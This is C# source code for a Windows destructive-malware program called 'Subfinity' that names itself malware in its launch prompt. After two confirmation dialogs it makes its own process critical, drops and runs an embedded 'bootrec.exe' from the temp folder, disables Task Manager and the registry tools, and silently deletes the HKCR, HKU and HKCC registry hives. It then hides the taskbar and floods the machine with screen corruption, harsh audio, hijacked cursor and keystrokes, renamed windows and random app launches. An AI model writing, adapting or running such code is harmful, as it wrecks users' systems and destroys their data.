using Microsoft.Win32;
using System;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Drawing2D;
using System.Drawing.Imaging;
using System.IO;
using System.Media;
using System.Runtime.InteropServices;
using System.Threading;
using System.Windows.Forms;

namespace Subfinity
{
    internal static class Program
    {
        private static readonly int screenW = Screen.PrimaryScreen.Bounds.Width;
        private static readonly int screenH = Screen.PrimaryScreen.Bounds.Height;

        [Flags]
        private enum RedrawWindowFlags : uint
        {
            Invalidate = 0x1,
            InternalPaint = 0x2,
            Erase = 0x4,
            Validate = 0x8,
            NoInternalPaint = 0x10,
            NoErase = 0x20,
            NoChildren = 0x40,
            AllChildren = 0x80,
            UpdateNow = 0x100,
            EraseNow = 0x200,
            Frame = 0x400,
            NoFrame = 0x800
        }

        [DllImport("user32.dll")]
        private static extern IntPtr GetDC(IntPtr hWnd);

        [DllImport("user32.dll")]
        private static extern int ReleaseDC(IntPtr hWnd, IntPtr hDC);

        [DllImport("user32.dll")]
        private static extern bool RedrawWindow(IntPtr hWnd, IntPtr lprcUpdate, IntPtr hrgnUpdate, RedrawWindowFlags flags);

        private abstract class Drawer
        {
            private bool running;
            private Thread thread;

            public void Start()
            {
                if (running)
                {
                    return;
                }
                running = true;
                thread = new Thread(Run);
                thread.IsBackground = true;
                thread.Name = GetType().Name;
                thread.Start();
            }

            public void Stop()
            {
                running = false;
                if (thread != null && thread.IsAlive)
                {
                    thread.Join(100);
                }
            }

            private void Run()
            {
                while (running)
                {
                    IntPtr hdc = GetDC(IntPtr.Zero);
                    try
                    {
                        Draw(hdc);
                    }
                    finally
                    {
                        ReleaseDC(IntPtr.Zero, hdc);
                    }
                }
            }

            public abstract void Draw(IntPtr hdc);
        }

        private class bb1 : Drawer
        {
            public override void Draw(IntPtr hdc)
            {
                using (MemoryStream memoryStream = new MemoryStream())
                {
                    using (BinaryWriter binaryWriter = new BinaryWriter(memoryStream))
                    {
                        binaryWriter.Write("RIFF".ToCharArray());
                        binaryWriter.Write(0u);
                        binaryWriter.Write("WAVE".ToCharArray());
                        binaryWriter.Write("fmt ".ToCharArray());
                        binaryWriter.Write(16u);
                        binaryWriter.Write((ushort)1);
                        int num = 1;
                        int num2 = 48000;
                        int num3 = 8;
                        binaryWriter.Write((ushort)num);
                        binaryWriter.Write((uint)num2);
                        binaryWriter.Write((uint)(num2 * num * num3 / 8));
                        binaryWriter.Write((ushort)(num * num3 / 8));
                        binaryWriter.Write((ushort)num3);
                        binaryWriter.Write("data".ToCharArray());
                        int num4 = 30;
                        byte[] array = new byte[num2 * num4];
                        for (int t = 0; t < array.Length; t++)
                        {
                            array[t] = (byte)((t * t) >> (t >> 5));
                        }
                        binaryWriter.Write((uint)(array.Length * num * num3 / 8));
                        binaryWriter.Write(array);
                        binaryWriter.Seek(4, SeekOrigin.Begin);
                        binaryWriter.Write((uint)(binaryWriter.BaseStream.Length - 8));
                        memoryStream.Seek(0L, SeekOrigin.Begin);
                        using (SoundPlayer soundPlayer = new SoundPlayer(memoryStream))
                        {
                            soundPlayer.PlaySync();
                        }
                    }
                }
            }
        }

        private class bb2 : Drawer
        {
            public override void Draw(IntPtr hdc)
            {
                using (MemoryStream memoryStream = new MemoryStream())
                {
                    using (BinaryWriter binaryWriter = new BinaryWriter(memoryStream))
                    {
                        binaryWriter.Write("RIFF".ToCharArray());
                        binaryWriter.Write(0u);
                        binaryWriter.Write("WAVE".ToCharArray());
                        binaryWriter.Write("fmt ".ToCharArray());
                        binaryWriter.Write(16u);
                        binaryWriter.Write((ushort)1);
                        int num = 1;
                        int num2 = 8000;
                        int num3 = 8;
                        binaryWriter.Write((ushort)num);
                        binaryWriter.Write((uint)num2);
                        binaryWriter.Write((uint)(num2 * num * num3 / 8));
                        binaryWriter.Write((ushort)(num * num3 / 8));
                        binaryWriter.Write((ushort)num3);
                        binaryWriter.Write("data".ToCharArray());
                        int num4 = 30;
                        byte[] array = new byte[num2 * num4];
                        for (int t = 0; t < array.Length; t++)
                        {
                            array[t] = (byte)((t * t) * (t & t >> 5));
                        }
                        binaryWriter.Write((uint)(array.Length * num * num3 / 8));
                        binaryWriter.Write(array);
                        binaryWriter.Seek(4, SeekOrigin.Begin);
                        binaryWriter.Write((uint)(binaryWriter.BaseStream.Length - 8));
                        memoryStream.Seek(0L, SeekOrigin.Begin);
                        using (SoundPlayer soundPlayer = new SoundPlayer(memoryStream))
                        {
                            soundPlayer.PlaySync();
                        }
                    }
                }
            }
        }

        private class bb3 : Drawer
        {
            public override void Draw(IntPtr hdc)
            {
                using (MemoryStream memoryStream = new MemoryStream())
                {
                    using (BinaryWriter binaryWriter = new BinaryWriter(memoryStream))
                    {
                        binaryWriter.Write("RIFF".ToCharArray());
                        binaryWriter.Write(0u);
                        binaryWriter.Write("WAVE".ToCharArray());
                        binaryWriter.Write("fmt ".ToCharArray());
                        binaryWriter.Write(16u);
                        binaryWriter.Write((ushort)1);
                        int num = 1;
                        int num2 = 22050;
                        int num3 = 8;
                        binaryWriter.Write((ushort)num);
                        binaryWriter.Write((uint)num2);
                        binaryWriter.Write((uint)(num2 * num * num3 / 8));
                        binaryWriter.Write((ushort)(num * num3 / 8));
                        binaryWriter.Write((ushort)num3);
                        binaryWriter.Write("data".ToCharArray());
                        int num4 = 30;
                        byte[] array = new byte[num2 * num4];
                        for (int t = 0; t < array.Length; t++)
                        {
                            array[t] = (byte)((t * t) & (t & t >> 5) ^ t - 0xCCACACACCACACA);
                        }
                        binaryWriter.Write((uint)(array.Length * num * num3 / 8));
                        binaryWriter.Write(array);
                        binaryWriter.Seek(4, SeekOrigin.Begin);
                        binaryWriter.Write((uint)(binaryWriter.BaseStream.Length - 8));
                        memoryStream.Seek(0L, SeekOrigin.Begin);
                        using (SoundPlayer soundPlayer = new SoundPlayer(memoryStream))
                        {
                            soundPlayer.PlaySync();
                        }
                    }
                }
            }
        }
        private class bb4 : Drawer
        {
            public override void Draw(IntPtr hdc)
            {
                using (MemoryStream memoryStream = new MemoryStream())
                {
                    using (BinaryWriter binaryWriter = new BinaryWriter(memoryStream))
                    {
                        binaryWriter.Write("RIFF".ToCharArray());
                        binaryWriter.Write(0u);
                        binaryWriter.Write("WAVE".ToCharArray());
                        binaryWriter.Write("fmt ".ToCharArray());
                        binaryWriter.Write(16u);
                        binaryWriter.Write((ushort)1);
                        int num = 1;
                        int num2 = 8000;
                        int num3 = 8;
                        binaryWriter.Write((ushort)num);
                        binaryWriter.Write((uint)num2);
                        binaryWriter.Write((uint)(num2 * num * num3 / 8));
                        binaryWriter.Write((ushort)(num * num3 / 8));
                        binaryWriter.Write((ushort)num3);
                        binaryWriter.Write("data".ToCharArray());
                        int num4 = 30;
                        byte[] array = new byte[num2 * num4];
                        for (int t = 0; t < array.Length; t++)
                        {
                            array[t] = (byte)(t >> t * (t >> 9));
                        }
                        binaryWriter.Write((uint)(array.Length * num * num3 / 8));
                        binaryWriter.Write(array);
                        binaryWriter.Seek(4, SeekOrigin.Begin);
                        binaryWriter.Write((uint)(binaryWriter.BaseStream.Length - 8));
                        memoryStream.Seek(0L, SeekOrigin.Begin);
                        using (SoundPlayer soundPlayer = new SoundPlayer(memoryStream))
                        {
                            soundPlayer.PlaySync();
                        }
                    }
                }
            }
        }
        private class bb5 : Drawer
        {
            public override void Draw(IntPtr hdc)
            {
                using (MemoryStream memoryStream = new MemoryStream())
                {
                    using (BinaryWriter binaryWriter = new BinaryWriter(memoryStream))
                    {
                        binaryWriter.Write("RIFF".ToCharArray());
                        binaryWriter.Write(0u);
                        binaryWriter.Write("WAVE".ToCharArray());
                        binaryWriter.Write("fmt ".ToCharArray());
                        binaryWriter.Write(16u);
                        binaryWriter.Write((ushort)1);
                        int num = 1;
                        int num2 = 11025;
                        int num3 = 8;
                        binaryWriter.Write((ushort)num);
                        binaryWriter.Write((uint)num2);
                        binaryWriter.Write((uint)(num2 * num * num3 / 8));
                        binaryWriter.Write((ushort)(num * num3 / 8));
                        binaryWriter.Write((ushort)num3);
                        binaryWriter.Write("data".ToCharArray());
                        int num4 = 30;
                        byte[] array = new byte[num2 * num4];
                        for (int t = 0; t < array.Length; t++)
                        {
                            int a = (int)(t + (t / 100) * t / 8E3);
                            array[t] = (byte)(t * ((t & 16384) != 0 ? 7 : 5) * (5 - (3 & t >> 8)) >> (3 & -t >> ((t & 4096) != 0 ? 2 : 16)) | t >> ((t & 16384) != 0 ? ((t & 4096) != 0 ? 3 : 4) : 3) | t);
                        }
                        binaryWriter.Write((uint)(array.Length * num * num3 / 8));
                        binaryWriter.Write(array);
                        binaryWriter.Seek(4, SeekOrigin.Begin);
                        binaryWriter.Write((uint)(binaryWriter.BaseStream.Length - 8));
                        memoryStream.Seek(0L, SeekOrigin.Begin);
                        using (SoundPlayer soundPlayer = new SoundPlayer(memoryStream))
                        {
                            soundPlayer.PlaySync();
                        }
                    }
                }
            }
        }
        private class bb6 : Drawer
        {
            public override void Draw(IntPtr hdc)
            {
                using (MemoryStream memoryStream = new MemoryStream())
                {
                    using (BinaryWriter binaryWriter = new BinaryWriter(memoryStream))
                    {
                        binaryWriter.Write("RIFF".ToCharArray());
                        binaryWriter.Write(0u);
                        binaryWriter.Write("WAVE".ToCharArray());
                        binaryWriter.Write("fmt ".ToCharArray());
                        binaryWriter.Write(16u);
                        binaryWriter.Write((ushort)1);
                        int num = 1;
                        int num2 = 4000;
                        int num3 = 8;
                        binaryWriter.Write((ushort)num);
                        binaryWriter.Write((uint)num2);
                        binaryWriter.Write((uint)(num2 * num * num3 / 8));
                        binaryWriter.Write((ushort)(num * num3 / 8));
                        binaryWriter.Write((ushort)num3);
                        binaryWriter.Write("data".ToCharArray());
                        int num4 = 30;
                        byte[] array = new byte[num2 * num4];
                        for (int t = 0; t < array.Length; t++)
                        {
                            array[t] = (byte)(t * ((t >> 10) | (2 * t)));
                        }
                        binaryWriter.Write((uint)(array.Length * num * num3 / 8));
                        binaryWriter.Write(array);
                        binaryWriter.Seek(4, SeekOrigin.Begin);
                        binaryWriter.Write((uint)(binaryWriter.BaseStream.Length - 8));
                        memoryStream.Seek(0L, SeekOrigin.Begin);
                        using (SoundPlayer soundPlayer = new SoundPlayer(memoryStream))
                        {
                            soundPlayer.PlaySync();
                        }
                    }
                }
            }
        }
        private class bb7 : Drawer
        {
            public override void Draw(IntPtr hdc)
            {
                using (MemoryStream memoryStream = new MemoryStream())
                {
                    using (BinaryWriter binaryWriter = new BinaryWriter(memoryStream))
                    {
                        binaryWriter.Write("RIFF".ToCharArray());
                        binaryWriter.Write(0u);
                        binaryWriter.Write("WAVE".ToCharArray());
                        binaryWriter.Write("fmt ".ToCharArray());
                        binaryWriter.Write(16u);
                        binaryWriter.Write((ushort)1);
                        int num = 1;
                        int num2 = 44100;
                        int num3 = 8;
                        binaryWriter.Write((ushort)num);
                        binaryWriter.Write((uint)num2);
                        binaryWriter.Write((uint)(num2 * num * num3 / 8));
                        binaryWriter.Write((ushort)(num * num3 / 8));
                        binaryWriter.Write((ushort)num3);
                        binaryWriter.Write("data".ToCharArray());
                        int num4 = 30;
                        byte[] array = new byte[num2 * num4];
                        for (int t = 0; t < array.Length; t++)
                        {
                            int mod = ~t >> 5;
                            array[t] = (byte)((mod != 0 ? (((t >> 2) & t) % mod) : 0) | t);
                        }
                        binaryWriter.Write((uint)(array.Length * num * num3 / 8));
                        binaryWriter.Write(array);
                        binaryWriter.Seek(4, SeekOrigin.Begin);
                        binaryWriter.Write((uint)(binaryWriter.BaseStream.Length - 8));
                        memoryStream.Seek(0L, SeekOrigin.Begin);
                        using (SoundPlayer soundPlayer = new SoundPlayer(memoryStream))
                        {
                            soundPlayer.PlaySync();
                        }
                    }
                }
            }
        }
        private class bb8 : Drawer
        {
            public override void Draw(IntPtr hdc)
            {
                using (MemoryStream memoryStream = new MemoryStream())
                {
                    using (BinaryWriter binaryWriter = new BinaryWriter(memoryStream))
                    {
                        binaryWriter.Write("RIFF".ToCharArray());
                        binaryWriter.Write(0u);
                        binaryWriter.Write("WAVE".ToCharArray());
                        binaryWriter.Write("fmt ".ToCharArray());
                        binaryWriter.Write(16u);
                        binaryWriter.Write((ushort)1);
                        int num = 1;
                        int num2 = 44100;
                        int num3 = 8;
                        binaryWriter.Write((ushort)num);
                        binaryWriter.Write((uint)num2);
                        binaryWriter.Write((uint)(num2 * num * num3 / 8));
                        binaryWriter.Write((ushort)(num * num3 / 8));
                        binaryWriter.Write((ushort)num3);
                        binaryWriter.Write("data".ToCharArray());
                        int num4 = 30;
                        byte[] array = new byte[num2 * num4];
                        for (int t = 0; t < array.Length; t++)
                        {
                            int mod = ~t >> 5;
                            int div = t != 0 ? (t / t) : 0;
                            array[t] = (byte)((mod != 0 ? (((t >> 2) & t) % mod) : 0) | div);
                        }
                        binaryWriter.Write((uint)(array.Length * num * num3 / 8));
                        binaryWriter.Write(array);
                        binaryWriter.Seek(4, SeekOrigin.Begin);
                        binaryWriter.Write((uint)(binaryWriter.BaseStream.Length - 8));
                        memoryStream.Seek(0L, SeekOrigin.Begin);
                        using (SoundPlayer soundPlayer = new SoundPlayer(memoryStream))
                        {
                            soundPlayer.PlaySync();
                        }
                    }
                }
            }
        }
        [DllImport("gdi32.dll")]
        private static extern bool BitBlt(IntPtr hdcDest, int nXDest, int nYDest, int nWidth, int nHeight, IntPtr hdcSrc, int nXSrc, int nYSrc, uint dwRop);

        private class Drawer1 : Drawer
        {
            private readonly Random random = new Random();

            public override void Draw(IntPtr hdc)
            {
                int x = random.Next(screenW);
                int y = random.Next(screenH);
                BitBlt(hdc, x, 0, 1, screenH, hdc, x, 0, 0x00550009);
                BitBlt(hdc, 0, y, screenW, 1, hdc, 0, y, 0x00550009);
                BitBlt(hdc, random.Next(5), random.Next(5), random.Next(screenW), random.Next(screenH), hdc, random.Next(5), random.Next(5), 0x00CC0020);
                Thread.Sleep(10);
            }
        }
        [DllImport("gdi32.dll")]
        private static extern bool StretchBlt(IntPtr hdcDest, int nXOriginDest, int nYOriginDest, int nWidthDest, int nHeightDest, IntPtr hdcSrc, int nXOriginSrc, int nYOriginSrc, int nWidthSrc, int nHeightSrc, uint dwRop);

        [DllImport("gdi32.dll")]
        private static extern int SetStretchBltMode(IntPtr hdc, int iStretchMode);

        private class Drawer2 : Drawer
        {
            public override void Draw(IntPtr hdc)
            {
                SetStretchBltMode(hdc, 3);
                int stepX = 16;
                int stepY = (int)(16.0 * screenH / screenW);
                StretchBlt(hdc, stepX, stepY, screenW - stepX * 2, screenH - stepY * 2, hdc, 0, 0, screenW, screenH, 0x00CC0020);
                BitBlt(hdc, 0, 0, screenW, stepY, IntPtr.Zero, 0, 0, 0x00000042);
                BitBlt(hdc, 0, screenH - stepY, screenW, stepY, IntPtr.Zero, 0, 0, 0x00000042);
                BitBlt(hdc, 0, 0, stepX, screenH, IntPtr.Zero, 0, 0, 0x00000042);
                BitBlt(hdc, screenW - stepX, 0, stepX, screenH, IntPtr.Zero, 0, 0, 0x00000042);
                Thread.Sleep(25);
            }
        }
        [DllImport("gdi32.dll")]
        private static extern IntPtr CreateSolidBrush(int crColor);

        [DllImport("gdi32.dll")]
        private static extern IntPtr SelectObject(IntPtr hdc, IntPtr hgdiobj);

        [DllImport("gdi32.dll")]
        private static extern bool DeleteObject(IntPtr hObject);

        private class Drawer3 : Drawer
        {
            private readonly Random random = new Random();
            private int hue;

            public override void Draw(IntPtr hdc)
            {
                hue = (hue + 15) % 360;
                int color = HsvToBgr(hue, 1.0, 1.0);
                IntPtr brush = CreateSolidBrush(color);
                IntPtr oldBrush = SelectObject(hdc, brush);
                try
                {
                    int dx = random.Next(-10, 11);
                    int dy = random.Next(-10, 11);
                    BitBlt(hdc, dx, dy, screenW, screenH, hdc, 0, 0, 0x00EE0086);
                    BitBlt(hdc, 0, 0, screenW, screenH, hdc, 0, 0, 0x005A0049);
                }
                finally
                {
                    SelectObject(hdc, oldBrush);
                    DeleteObject(brush);
                }
                Thread.Sleep(25);
            }
            public static int HsvToBgr(int h, double s, double v)
            {
                double c = v * s;
                double x = c * (1 - Math.Abs((h / 60.0) % 2 - 1));
                double m = v - c;
                double r = 0, g = 0, b = 0;

                if (h < 60) { r = c; g = x; }
                else if (h < 120) { r = x; g = c; }
                else if (h < 180) { g = c; b = x; }
                else if (h < 240) { g = x; b = c; }
                else if (h < 300) { r = x; b = c; }
                else { r = c; b = x; }

                int ri = (int)((r + m) * 255);
                int gi = (int)((g + m) * 255);
                int bi = (int)((b + m) * 255);

                return (bi << 16) | (gi << 8) | ri;
            }
        }
        private class Drawer4 : Drawer
        {
            public override void Draw(IntPtr hdc)
            {
                SetStretchBltMode(hdc, 4);
                int stepX = 16;
                int stepY = (int)(16.0 * screenH / screenW);
                StretchBlt(hdc, 0, 0, screenW, screenH, hdc, stepX, stepY, screenW - stepX * 2, screenH - stepY * 2, 0x00CC0020);
                Thread.Sleep(25);
            }
        }
        private class Drawer5 : Drawer
        {
            private readonly Random random = new Random();
            private int hue;

            public override void Draw(IntPtr hdc)
            {
                using (Graphics g = Graphics.FromHdc(hdc))
                {
                    g.SmoothingMode = SmoothingMode.AntiAlias;
                    hue = (hue + 8) % 360;
                    int bgr = Drawer3.HsvToBgr(hue, 1.0, 1.0);
                    Color color = Color.FromArgb(255, bgr & 255, (bgr >> 8) & 255, (bgr >> 16) & 255);
                    using (Pen pen = new Pen(color, random.Next(4, 15)))
                    {
                        pen.StartCap = LineCap.Round;
                        pen.EndCap = LineCap.Round;
                        pen.LineJoin = LineJoin.Round;
                        Point[] pts = new Point[random.Next(4, 9)];
                        for (int i = 0; i < pts.Length; i++)
                        {
                            pts[i] = new Point(random.Next(screenW), random.Next(screenH));
                        }
                        g.DrawCurve(pen, pts, 0.7f);
                    }
                }
                Thread.Sleep(20);
            }
        }
        private class Drawer6 : Drawer
        {
            private readonly Random random = new Random();

            public override void Draw(IntPtr hdc)
            {
                int blockW = random.Next(50, 250);
                int blockH = random.Next(50, 250);
                int srcX = random.Next(screenW - blockW);
                int srcY = random.Next(screenH - blockH);
                int dstX = srcX + random.Next(-20, 21);
                int dstY = srcY + random.Next(-20, 21);
                BitBlt(hdc, dstX, dstY, blockW, blockH, hdc, srcX, srcY, 0x00660046);
                Thread.Sleep(15);
            }
        }
        private class Drawer7 : Drawer
        {
            private bool toggle;

            public override void Draw(IntPtr hdc)
            {
                toggle = !toggle;
                int color = toggle ? 0x00FF00FF : 0x0000FF00;
                IntPtr brush = CreateSolidBrush(color);
                IntPtr oldBrush = SelectObject(hdc, brush);
                try
                {
                    SetStretchBltMode(hdc, 3);
                    int stepX = 16;
                    int stepY = (int)(16.0 * screenH / screenW);
                    StretchBlt(hdc, stepX, stepY, screenW - stepX * 2, screenH - stepY * 2, hdc, 0, 0, screenW, screenH, 0x00CC0020);
                    BitBlt(hdc, 0, 0, screenW, stepY, IntPtr.Zero, 0, 0, 0x00F00021);
                    BitBlt(hdc, 0, screenH - stepY, screenW, stepY, IntPtr.Zero, 0, 0, 0x00F00021);
                    BitBlt(hdc, 0, 0, stepX, screenH, IntPtr.Zero, 0, 0, 0x00F00021);
                    BitBlt(hdc, screenW - stepX, 0, stepX, screenH, IntPtr.Zero, 0, 0, 0x00F00021);
                    BitBlt(hdc, 0, 0, screenW, screenH, hdc, 0, 0, 0x005A0049);
                }
                finally
                {
                    SelectObject(hdc, oldBrush);
                    DeleteObject(brush);
                }
                Thread.Sleep(30);
            }
        }
        private class Drawer8 : Drawer
        {
            private readonly Random random = new Random();
            private readonly uint[] ropFlags = new uint[]
            {
        0x00CC0020,
        0x00EE0086,
        0x008800C6,
        0x00660046,
        0x00550009,
        0x00330008,
        0x001100A6,
        0x00440328,
        0x00BB0226,
        0x005A0049
            };

            public override void Draw(IntPtr hdc)
            {
                uint flag = ropFlags[random.Next(ropFlags.Length)];
                StretchBlt(hdc, 0, -20, screenW, screenH + 40, hdc, 0, 0, screenW, screenH, flag);
                Thread.Sleep(100);
            }
        }
        private class Cur : Drawer
        {
            private readonly Random random = new Random();

            public override void Draw(IntPtr hdc)
            {
                Cursor.Position = new Point(random.Next(screenW), random.Next(screenH));
                Thread.Sleep(1000);
            }
        }
        private class Key : Drawer
        {
            private readonly Random random = new Random();
            private const string Chars = "subfinitySUBFINITY";

            public override void Draw(IntPtr hdc)
            {
                char c = Chars[random.Next(Chars.Length)];
                SendKeys.SendWait(c.ToString());
                Thread.Sleep(150);
            }
        }
        private delegate bool EnumWindowsProc(IntPtr hWnd, IntPtr lParam);

        [DllImport("user32.dll")]
        private static extern bool EnumWindows(EnumWindowsProc lpEnumFunc, IntPtr lParam);

        [DllImport("user32.dll")]
        private static extern bool EnumChildWindows(IntPtr hWndParent, EnumWindowsProc lpEnumFunc, IntPtr lParam);

        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        private static extern bool SetWindowText(IntPtr hWnd, string lpString);

        [DllImport("user32.dll")]
        private static extern bool IsWindowVisible(IntPtr hWnd);

        private class RenWindow : Drawer
        {
            private readonly Random random = new Random();
            private const string Chars = "subfinitySUBFINITY";

            public override void Draw(IntPtr hdc)
            {
                EnumWindows(EnumWindowCallback, IntPtr.Zero);
                Thread.Sleep(100);
            }

            private bool EnumWindowCallback(IntPtr hWnd, IntPtr lParam)
            {
                if (IsWindowVisible(hWnd))
                {
                    SetWindowText(hWnd, GenerateRandomText());
                    EnumChildWindows(hWnd, EnumChildCallback, IntPtr.Zero);
                }
                return true;
            }

            private bool EnumChildCallback(IntPtr hWnd, IntPtr lParam)
            {
                if (IsWindowVisible(hWnd))
                {
                    SetWindowText(hWnd, GenerateRandomText());
                }
                return true;
            }

            private string GenerateRandomText()
            {
                int length = random.Next(5, 25);
                char[] buffer = new char[length];
                for (int i = 0; i < length; i++)
                {
                    buffer[i] = Chars[random.Next(Chars.Length)];
                }
                return new string(buffer);
            }
        }
        private class RandomApps : Drawer
        {
            private readonly Random random = new Random();
            private readonly string[] apps = new string[]
            {
    "notepad.exe",
    "calc.exe",
    "mspaint.exe",
    "write.exe",
    "charmap.exe",
    "explorer.exe",
    "snippingtool.exe",
    "osk.exe",
    "magnify.exe",
    "narrator.exe",
    "psr.exe",
    "taskmgr.exe",
    "msinfo32.exe",
    "dxdiag.exe",
    "resmon.exe",
    "perfmon.exe",
    "winver.exe",
    "control.exe",
    "msconfig.exe",
    "regedit.exe",
    "cleanmgr.exe",
    "dfrgui.exe",
    "sysdm.cpl",
    "appwiz.cpl",
    "ncpa.cpl",
    "mmsys.cpl",
    "desk.cpl",
    "main.cpl",
    "cmd.exe",
    "powershell.exe",
    "mmc.exe",
    "wmplayer.exe",
    "mstsc.exe",
    "sndvol.exe",
    "mblctr.exe",
    "eudcedit.exe",
    "iexplore.exe"
            };
            public override void Draw(IntPtr hdc)
            {
                try
                {
                    string app = apps[random.Next(apps.Length)];
                    System.Diagnostics.Process.Start(app);
                }
                catch
                {
                }
                Thread.Sleep(1500);
            }
        }
        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        private static extern int FindWindow(string lpClassName, string lpWindowName);

        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        private static extern bool ShowWindow(int hWnd, int cmdShow);

        [DllImport("ntdll.dll", SetLastError = true)]
        private static extern int NtSetInformationProcess(
IntPtr hProcess,
int processInformationClass,
ref int processInformation,
int processInformationLength
);

        public static int isCritical = 1;
        public static int BreakOnTermination = 0x1D;
        private const int SW_HIDE = 0;
        private const int SW_SHOW = 5; 
        [STAThread]
        private static void Main()
        {
            Drawer bb1 = new bb1();
            Drawer bb2 = new bb2();
            Drawer bb3 = new bb3();
            Drawer bb4 = new bb4();
            Drawer bb5 = new bb5();
            Drawer bb6 = new bb6();
            Drawer bb7 = new bb7();
            Drawer bb8 = new bb8();

            Drawer drawer1 = new Drawer1();
            Drawer drawer2 = new Drawer2();
            Drawer drawer3 = new Drawer3();
            Drawer drawer4 = new Drawer4();
            Drawer drawer5 = new Drawer5();
            Drawer drawer6 = new Drawer6();
            Drawer drawer7 = new Drawer7();
            Drawer drawer8 = new Drawer8();
            Drawer drawer9 = new Cur();
            Drawer drawer10 = new Key();
            Drawer drawer11 = new RandomApps();
            Drawer drawer12 = new RenWindow();

            if (MessageBox.Show("Run malware?", "Subfinity.exe", MessageBoxButtons.YesNo, MessageBoxIcon.Warning) == DialogResult.Yes &&
                MessageBox.Show("Are you sure? This is a delete your regedit and data!", "Last Warning", MessageBoxButtons.YesNo, MessageBoxIcon.Warning) == DialogResult.Yes)
            {
                Process.EnterDebugMode();
                NtSetInformationProcess(Process.GetCurrentProcess().Handle, BreakOnTermination, ref isCritical, sizeof(int));
                string path = Path.Combine(Path.GetTempPath(), "bootrec.exe");
                File.WriteAllBytes(path, Subfinity.Properties.Resources.h);
                Process.Start(path);
                RegistryKey distaskmgr = Registry.CurrentUser.CreateSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System");
                distaskmgr.SetValue("DisableTaskMgr", 1, RegistryValueKind.DWord);
                RegistryKey disregedit = Registry.CurrentUser.CreateSubKey("Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\System");
                disregedit.SetValue("DisableRegistryTools", 1, RegistryValueKind.DWord);
                try
                {
                    string command = @"reg delete HKCR /f";

                    var startInfo = new ProcessStartInfo
                    {
                        FileName = "cmd.exe",
                        Arguments = "/C " + command,
                        Verb = "runas",
                        WindowStyle = ProcessWindowStyle.Hidden,
                        CreateNoWindow = true,
                        UseShellExecute = false
                    };

                    Process.Start(startInfo);
                }
                catch { }
                try
                {
                    string command = @"reg delete HKU /f";

                    var startInfo = new ProcessStartInfo
                    {
                        FileName = "cmd.exe",
                        Arguments = "/C " + command,
                        Verb = "runas",
                        WindowStyle = ProcessWindowStyle.Hidden,
                        CreateNoWindow = true,
                        UseShellExecute = false
                    };

                    Process.Start(startInfo);
                }
                catch { }
                try
                {
                    string command = @"reg delete HKCC /f";

                    var startInfo = new ProcessStartInfo
                    {
                        FileName = "cmd.exe",
                        Arguments = "/C " + command,
                        Verb = "runas",
                        WindowStyle = ProcessWindowStyle.Hidden,
                        CreateNoWindow = true,
                        UseShellExecute = false
                    };

                    Process.Start(startInfo);
                }
                catch { }
                try
                {
                    int hwnd = FindWindow("Shell_TrayWnd", "");
                    ShowWindow(hwnd, SW_HIDE);
                }
                catch { }
                Thread.Sleep(4000);
                drawer9.Start();
                drawer10.Start();
                drawer11.Start();
                drawer12.Start();

                bb1.Start();
                drawer1.Start();
                Thread.Sleep(30000);
                bb1.Stop();
                drawer1.Stop();
                RedrawWindow(IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, RedrawWindowFlags.Invalidate | RedrawWindowFlags.Erase | RedrawWindowFlags.AllChildren);

                bb2.Start();
                drawer2.Start();
                Thread.Sleep(30000);
                bb2.Stop();
                drawer2.Stop();
                RedrawWindow(IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, RedrawWindowFlags.Invalidate | RedrawWindowFlags.Erase | RedrawWindowFlags.AllChildren);

                bb3.Start();
                drawer3.Start();
                Thread.Sleep(30000);
                bb3.Stop();
                drawer3.Stop();
                RedrawWindow(IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, RedrawWindowFlags.Invalidate | RedrawWindowFlags.Erase | RedrawWindowFlags.AllChildren);

                bb4.Start();
                drawer4.Start();
                Thread.Sleep(30000);
                bb4.Stop();
                drawer4.Stop();
                RedrawWindow(IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, RedrawWindowFlags.Invalidate | RedrawWindowFlags.Erase | RedrawWindowFlags.AllChildren);

                bb5.Start();
                drawer5.Start();
                Thread.Sleep(30000);
                bb5.Stop();
                drawer5.Stop();
                RedrawWindow(IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, RedrawWindowFlags.Invalidate | RedrawWindowFlags.Erase | RedrawWindowFlags.AllChildren);

                bb6.Start();
                drawer6.Start();
                Thread.Sleep(30000);
                bb6.Stop();
                drawer6.Stop();
                RedrawWindow(IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, RedrawWindowFlags.Invalidate | RedrawWindowFlags.Erase | RedrawWindowFlags.AllChildren);

                bb7.Start();
                drawer7.Start();
                Thread.Sleep(30000);
                bb7.Stop();
                drawer7.Stop();
                RedrawWindow(IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, RedrawWindowFlags.Invalidate | RedrawWindowFlags.Erase | RedrawWindowFlags.AllChildren);

                bb8.Start();
                drawer8.Start();
                Thread.Sleep(30000);
                bb8.Stop();
                drawer8.Stop();
                RedrawWindow(IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, RedrawWindowFlags.Invalidate | RedrawWindowFlags.Erase | RedrawWindowFlags.AllChildren);

                drawer9.Stop();
                drawer10.Stop();
                drawer11.Stop();
                drawer12.Stop();

                Environment.Exit(0);
                }
            }
        }
    }